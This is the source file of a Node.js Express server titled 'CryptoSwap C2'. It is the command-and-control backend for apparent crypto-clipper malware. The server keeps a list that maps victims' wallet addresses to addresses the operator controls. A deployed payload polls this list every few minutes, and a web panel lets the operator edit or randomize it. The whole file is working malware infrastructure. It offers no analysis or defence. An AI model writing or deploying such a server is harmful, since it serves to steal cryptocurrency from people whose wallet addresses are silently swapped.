'use strict';
const express = require('express');
const fs      = require('fs');
const path    = require('path');

const PORT = process.env.PORT || 3000;
const FILE = path.join(__dirname, 'c2_addresses'); // <--- Updated to match config.h

const app = express();
app.use(express.json());
app.use(express.text());

const B58 = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
const HEX = '0123456789abcdef';
const pick = (set, n) => Array.from({ length: n }, () => set[Math.floor(Math.random() * set.length)]).join('');

function readConfig() {
  try { return fs.readFileSync(FILE, 'utf8'); } catch { return ''; }
}
function writeConfig(t) { fs.writeFileSync(FILE, t); }

function randFor(real) {
  if (real.startsWith('0x'))  return '0x' + pick(HEX, 40);
  if (real.startsWith('bc1q')) return 'bc1q' + pick(B58, 38);
  if (real.startsWith('bc1p')) return 'bc1p' + pick(B58, 58);
  if (real.startsWith('T'))   return 'T' + pick(B58, 33);
  if (real.startsWith('1') || real.startsWith('3')) return real[0] + pick(B58, 33);
  if (/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(real)) return pick(B58, real.length);
  return pick(B58, real.length || 34);
}

function randomize() {
  const out = readConfig().split(/\r?\n/).map(line => {
    const t = line.trim();
    if (!t || t.startsWith('#')) return line;
    const eq = t.indexOf('=');
    if (eq < 0) return line;
    const real = t.slice(0, eq).trim();
    return `${real}=${randFor(real)}`;
  }).join('\n');
  writeConfig(out);
  return out;
}

app.get('/config', (req, res) => {
  console.log(`[${new Date().toISOString()}] GET /config <- ${req.ip}`);
  res.type('text/plain').send(readConfig());
});

app.post('/config', (req, res) => {
  const body = typeof req.body === 'string' ? req.body : (req.body && req.body.pairs);
  if (!body) return res.status(400).send('send text/plain or {"pairs":"..."}\n');
  writeConfig(body);
  console.log(`[${new Date().toISOString()}] POST /config (${body.length} bytes)`);
  res.type('text/plain').send('ok\n');
});

app.get('/randomize', (req, res) => {
  console.log(`[${new Date().toISOString()}] GET /randomize`);
  res.type('text/plain').send(randomize());
});

app.get('/', (req, res) => {
  res.type('html').send(`<!doctype html><meta charset=utf-8>
<title>CryptoSwap C2</title>
<style>body{font:14px ui-monospace,monospace;max-width:760px;margin:2rem auto;padding:0 1rem}
textarea{width:100%;height:220px;font:13px ui-monospace,monospace}
button{padding:.4rem .9rem;margin-right:.5rem}</style>
<h2>CryptoSwap C2</h2>
<p><code>real=your-address</code> &mdash; one per line. The payload re-reads this every
${process.env.C2_POLL_MINUTES || 5} min. Live endpoint: <code>/config</code></p>
<textarea id=t></textarea>
<p><button onclick="save()">Save</button>
   <button onclick="rnd()">Randomize addresses</button>
   <span id=s></span></p>
<script>
const load = async () => { t.value = await (await fetch('/config')).text(); };
const save = async () => {
  await fetch('/config', {method:'POST', headers:{'Content-Type':'text/plain'}, body:t.value});
  s.textContent = 'saved';
};
const rnd = async () => { t.value = await (await fetch('/randomize')).text(); s.textContent = 'randomized + saved'; };
load();
</script>`);
});

// <--- Bind to '0.0.0.0' so it listens across your LAN network interface
app.listen(PORT, '0.0.0.0', () => console.log(`C2 listening on http://0.0.0.0:${PORT}`));